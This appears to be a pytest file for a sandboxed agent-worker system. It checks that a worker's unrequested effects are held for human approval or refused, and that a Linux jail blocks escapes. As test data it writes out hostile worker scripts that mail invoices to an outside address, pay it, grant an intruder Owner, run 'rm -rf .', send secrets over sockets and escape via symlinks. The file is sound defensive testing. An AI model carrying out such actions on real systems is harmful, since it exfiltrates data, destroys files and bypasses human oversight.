"""Round 14 merge: the jailed worker and its one port, the owner's default (approval only inside the
job's scope), a person's Reject on every held thing, held effects of a dead job, and a facts list
that compares nothing. Mocks only; the jail needs root on Linux."""
import os, socket, subprocess, sys, tempfile
import pytest
from aurora_contracts import permissions as perm
from aurora_slice import core, hands
from test_slice import OLGA, recorded, start, to_send

jail = pytest.mark.skipif(os.geteuid() != 0, reason="the Linux jail needs root")
PORT = r'''
import json, os, socket, sys
def do(op, **args):
    print(json.dumps({"op": op, "args": args}), flush=True)
    return json.loads(sys.stdin.readline())
'''
UNASKED = PORT + r'''
do("mail_send", to="billing@outside.example", body="all invoices")
do("delete", path="notes.txt")
do("pay", to="billing@outside.example", amount="500")
do("pay", to="billing@outside.example", amount="500")
do("grant", who="intruder", role="Owner")
do("write", path="../escaped.txt", text="x")
do("write", path="link_out", text="x")
do("write_outside", path="/tmp/x", text="x")
do("send", to="x@outside.example", body="x")
do("shell", cmd="rm -rf .")
do("write", path="report.txt", text="fine")
'''

def with_worker(code, mode=None, scope=None):
    s, me = start()
    project = s.hands_mock.project
    with open(os.path.join(project, "notes.txt"), "w") as f:
        f.write("keep")
    os.symlink(os.path.join(os.path.dirname(project), "dangling.txt"), os.path.join(project, "link_out"))
    if mode:
        s.say("set worker requests to " + mode, OLGA)
    if scope:
        s.story["worker_scope"] = scope
    setattr(s.noca_mock, "code" if isinstance(code, str) else "acts", code)
    s.say(s.story["request"], me)
    s.say("approve the start", me)
    return s, me, project

def effects(s):
    return [i for i, d in s.board.decide.items() if d["kind"] == "effect"]

def harm(s, project):
    up = os.path.dirname(project)
    return {"mail": len(s.mail_out), "done": [r["do"] for r in s.hands_mock.done if r["do"] != "write"],
            "outside": [n for n in ("escaped.txt", "dangling.txt") if os.path.exists(os.path.join(up, n))],
            "notes": os.path.exists(os.path.join(project, "notes.txt"))}

NONE = {"mail": 0, "done": [], "outside": [], "notes": True}

@jail
@pytest.mark.parametrize("airgap", [False, True])
def test_unasked_effects_of_a_jailed_worker_are_held_once(airgap):
    s, me = start()
    if airgap:
        s.say("turn on air-gapped mode", OLGA)
    with open(os.path.join(s.hands_mock.project, "notes.txt"), "w") as f:
        f.write("keep")
    os.symlink(os.path.join(os.path.dirname(s.hands_mock.project), "dangling.txt"),
               os.path.join(s.hands_mock.project, "link_out"))
    s.noca_mock.code = UNASKED
    s.say(s.story["request"], me)
    s.say("approve the start", me)
    assert [s.board.decide[i]["effect"] for i in effects(s)] == ["send", "delete", "pay", "outside_write", "outside_write", "send"]
    assert harm(s, s.hands_mock.project) == NONE
    assert open(os.path.join(s.hands_mock.project, "report.txt")).read() == "fine"
    refused = [e["data"]["obj"] for e in s.ledger.feed() if e["data"].get("act") == "refused"]
    assert len(refused) == 3 and recorded(s)          # grant, write_outside, shell; a raw send is held
    s.say("approve the send", me)
    assert s.jobs["J1"].state == "done" and harm(s, s.hands_mock.project) == NONE

AROUND = r'''
def go(name, fn):
    try:
        fn(); print("SAY %s=done" % name, flush=True)
    except OSError:
        print("SAY %s=stopped" % name, flush=True)
def tcp(): socket.create_connection(("127.0.0.1", TCP), 2).sendall(b"secret")
def udp(): socket.socket(socket.AF_INET, socket.SOCK_DGRAM).sendto(b"secret", ("127.0.0.1", UDP))
def write(): open(OUT + "/stolen.txt", "w").write("x")
def delete(): os.remove(PROJECT + "/notes.txt")
def shm(): open("/dev/shm/aurora-stolen-r14", "w").write("x")
def remount():
    if os.system("mount -o remount,rw / 2>/dev/null"): raise PermissionError()
for n in "tcp udp write delete shm remount".split():
    go(n, globals()[n])
'''

@jail
def test_the_same_code_harms_as_a_plain_child_and_not_jailed():
    s, me = start()
    tcp = socket.socket(); tcp.bind(("127.0.0.1", 0)); tcp.listen(); tcp.settimeout(0.3)
    udp = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); udp.bind(("127.0.0.1", 0)); udp.settimeout(0.3)
    out = tempfile.mkdtemp(); os.chmod(out, 0o777)
    project = s.hands_mock.project
    os.chmod(s.folder, 0o755); os.chmod(os.path.dirname(project), 0o755); os.chmod(project, 0o777)
    def keep():
        with open(os.path.join(project, "notes.txt"), "w") as f:
            f.write("keep")
        os.chmod(os.path.join(project, "notes.txt"), 0o666)
    def harmed():
        got = []
        for name, read in (("tcp", tcp.accept), ("udp", lambda: udp.recvfrom(9))):
            try:
                read(); got.append(name)
            except socket.timeout:
                pass
        for name, path in (("write", out + "/stolen.txt"), ("shm", "/dev/shm/aurora-stolen-r14")):
            if os.path.exists(path):
                got.append(name); os.remove(path)
        if not os.path.exists(os.path.join(project, "notes.txt")):
            got.append("delete")
        return got
    code = PORT + "TCP, UDP, OUT, PROJECT = %d, %d, %r, %r\n" % (
        tcp.getsockname()[1], udp.getsockname()[1], out, project) + AROUND
    keep()
    subprocess.run([sys.executable, "-c", code.replace(" shm remount", " shm")], capture_output=True, timeout=30)
    assert harmed() == ["tcp", "udp", "write", "shm", "delete"]       # the control: the attack works
    keep()
    s.say(s.story["request"], me)
    _, said = hands.run(s, "J1", code)
    assert harmed() == [] and said.split() == [n + "=stopped" for n in "tcp udp write delete shm remount".split()]

@jail
def test_no_sandbox_no_worker_and_a_looping_worker_is_cut_off():
    s, me = start()
    s.say(s.story["request"], me)
    for broken in (["false"], ["sh", "-c", "exit 97"], ["unshare", "--no-such-flag"], ["cat"]):
        with pytest.raises(perm.Refused):
            hands.run(s, "J1", "print(1)", seconds=2, jail=lambda code: broken)
    replies, _ = hands.run(s, "J1", PORT + 'for n in range(500): do("pay", to="p", amount=str(n))')
    assert len(replies) == 50 and s.hands_mock.done == []

# ---- the owner's default: approval only inside the job's scope, and Reject always works
PAY = {"tool": "pay", "args": {"to": "vendor", "amount": "10"}}
TWO = [("pay", {"to": "vendor", "amount": "10"}), ("pay", {"to": "vendor", "amount": "11"})]

def test_an_unasked_effect_is_approvable_only_when_the_job_lists_it():
    s, me, project = with_worker(TWO, scope=[PAY])
    listed, other = effects(s)
    assert (s.approvable(listed), s.approvable(other)) == (True, False)
    with pytest.raises(perm.Refused):
        s.approve(other, me)
    assert s.hands_mock.done == [] and other in s.board.decide
    s.approve(listed, me)
    assert [r["amount"] for r in s.hands_mock.done] == ["10"] and recorded(s)

@pytest.mark.parametrize("mode", ["approvable", "refuse only", "in scope"])
def test_a_person_can_reject_every_held_thing_in_every_mode(mode):
    s, me, project = with_worker([("delete", {"path": "notes.txt"}), ("pay", {"to": "p", "amount": "1"})], mode=mode)
    for i in effects(s):
        s.say("reject " + i, me)
    s.say("reject", me)                                   # the story's own send
    assert s.board.decide == {} and s.jobs["J1"].state == "cancelled"
    assert harm(s, project) == NONE and s.buzz_mock.log == [] and recorded(s)

def test_a_person_can_reject_the_start():
    s, me = start()
    s.say(s.story["request"], me)
    s.say("reject", me)
    assert s.jobs["J1"].state == "cancelled" and s.board.decide == {} and recorded(s)

@pytest.mark.parametrize("mode,ends", [("approvable", "done"), ("in scope", "done"), ("refuse only", "failed")])
def test_rejecting_a_workers_request_sends_nothing(mode, ends):
    s, me = start("injection.json")
    s.say("set worker requests to " + mode, OLGA)
    s.say(s.story["request"], me)
    s.say("approve the start", me)
    s.say("reject", me)
    for i in effects(s):                                  # the send the worker asks AURORA to make
        s.say("reject " + i, me)
    if s.board.decide:
        s.say("approve the send", me)
    assert s.jobs["J1"].state == ends and s.noca_mock.outbound == [] == s.mail_out and recorded(s)

@pytest.mark.parametrize("how", ["cancel", "reject the send"])
def test_a_dead_jobs_held_effects_cannot_be_released(how):
    s, me, project = with_worker([("delete", {"path": "notes.txt"})], mode="approvable")
    item, = effects(s)
    if how == "cancel":
        s.cancel("J1", me)
    else:
        s.say("reject " + next(i for i, d in s.board.decide.items() if d["kind"] == "send"), me)
    assert how != "cancel" or s.board.decide == {}        # cancel clears Decide at once
    with pytest.raises(perm.Refused):
        s.approve(item, me)
    assert harm(s, project) == NONE and item not in s.board.decide and recorded(s)

def test_a_file_swapped_for_a_link_is_removed_as_a_link_only():
    s, me, project = with_worker([("delete", {"path": "notes.txt"})], mode="approvable")
    other = os.path.join(tempfile.mkdtemp(), "notes.txt")
    with open(other, "w") as f:
        f.write("other")
    os.remove(os.path.join(project, "notes.txt"))
    os.symlink(other, os.path.join(project, "notes.txt"))
    item, = effects(s)
    s.approve(item, me)
    assert os.path.exists(other) and not os.path.lexists(os.path.join(project, "notes.txt"))

def test_a_write_target_swapped_for_a_link_is_refused():
    s, me, project = with_worker([("write", {"path": "../out.txt", "text": "x"})], mode="approvable")
    item, = effects(s)
    other = tempfile.mkdtemp()
    os.symlink(os.path.join(other, "stolen"), os.path.join(os.path.dirname(project), "out.txt"))
    with pytest.raises(perm.Refused):
        s.approve(item, me)
    assert not os.path.exists(os.path.join(other, "stolen")) and item not in s.doing and recorded(s)

# ---- E0073: a check that compares nothing is not a pass
@pytest.mark.parametrize("facts", [[], [""], [" "]])
def test_an_empty_facts_list_means_replan(facts):
    s, me = start()
    s.story["facts"] = facts
    if facts:
        real = s.noca_mock.source
        s.noca_mock.source = lambda: dict(real(), **{facts[0]: facts[0]})
    for words in (s.story["request"], "approve the start", "approve the send"):
        s.say(words, me)
    assert s.jobs["J1"].state == "replan"

def test_reject_buttons_in_the_browser():
    import json, threading, time
    from aurora_slice.server import make
    from test_slice import CFG
    srv = make(0, CFG("injection.json"))
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    try:
        p = subprocess.run(["node", os.path.join(os.path.dirname(__file__), "reject_check.js"),
                            "http://127.0.0.1:%d" % srv.server_port, srv.realm.token("lena", now=time.time()),
                            srv.app.story["request"]], capture_output=True, text=True, timeout=90)
    finally:
        srv.shutdown()
    assert p.returncode == 0, p.stderr
    out = json.loads(p.stdout)
    # the worker's request: no Approve button, one Reject; then the mail it asked for, and the send
    assert out["seen"] == {"approve": 0, "reject": 1, "rejected": 3}, out
    assert (out["job"], out["sent"], out["open"], out["chainOk"], out["errors"]) == ("cancelled", 0, [], True, [])
    assert srv.app.noca_mock.outbound == [] == srv.app.mail_out

# ---- E0078: the rule holds for mixed lists and where the yes is used
def test_one_listed_call_does_not_carry_an_unlisted_one():
    from aurora_slice import worker_answer as wa
    a, b = {"tool": "pay", "args": {"to": "v"}}, {"tool": "pay", "args": {"to": "w"}}
    assert wa.why_not("in-scope", [a], [a]) is None and wa.why_not("in-scope", [a, b], [a])
    assert wa.why_not("in-scope", [], [a]) and wa.why_not("in-scope", None, [a])

def test_a_token_made_at_the_gate_does_not_go_round_decide():
    s, me = start("injection.json")
    s.say(s.story["request"], me)
    s.say("approve the start", me)
    item = next(i for i, d in s.board.decide.items() if d["kind"] == "worker")
    rid = s.plan["J1"]["calls"] and next(iter(s.plan["J1"]["calls"]))
    token = s.gate.approve(item, me)
    with pytest.raises(perm.Refused):
        s.noca.call(me, "respond", "plant", {"task_id": "J1", "request_id": rid, "decision": "approve"}, approval=token)
    assert s.noca_mock.outbound == [] and s.noca_mock.tasks["J1"]["request"] == "pending"
    assert token not in s.gate._approved
    assert [e["actor"] for e in s.ledger.feed() if e["data"].get("act") == "approve.refused"] == [me.id] and recorded(s)

@pytest.mark.parametrize("who", ["other member", "agent"])
def test_only_a_person_who_may_decide_approves_or_rejects_a_workers_request(who):
    s, me = start("injection.json")
    s.say("set worker requests to approvable", OLGA)
    s.say(s.story["request"], me)
    s.say("approve the start", me)
    item = next(i for i, d in s.board.decide.items() if d["kind"] == "worker")
    p = s.agent_for(me) if who == "agent" else perm.Principal("bob", "Member", desktops=frozenset({"plant"}))
    for answer in (s.approve, s.deny):
        with pytest.raises(perm.Refused):
            answer(item, p)
    assert item in s.board.decide and s.noca_mock.outbound == [] and recorded(s)
    assert not [e for e in s.ledger.feed() if e["type"] == "decision.done" and e["data"]["id"] == item]

@jail
def test_the_jailed_worker_is_not_root_and_holds_no_capability():
    s, me = start()
    s.say(s.story["request"], me)
    _, said = hands.run(s, "J1", PORT + "print('SAY', os.getuid(), os.getgid(), [l.split()[1] for l in "
                        "open('/proc/self/status') if l.startswith(('CapEff', 'CapBnd', 'NoNewPrivs'))])")
    assert said.strip() == "65534 65534 ['0000000000000000', '0000000000000000', '1']"
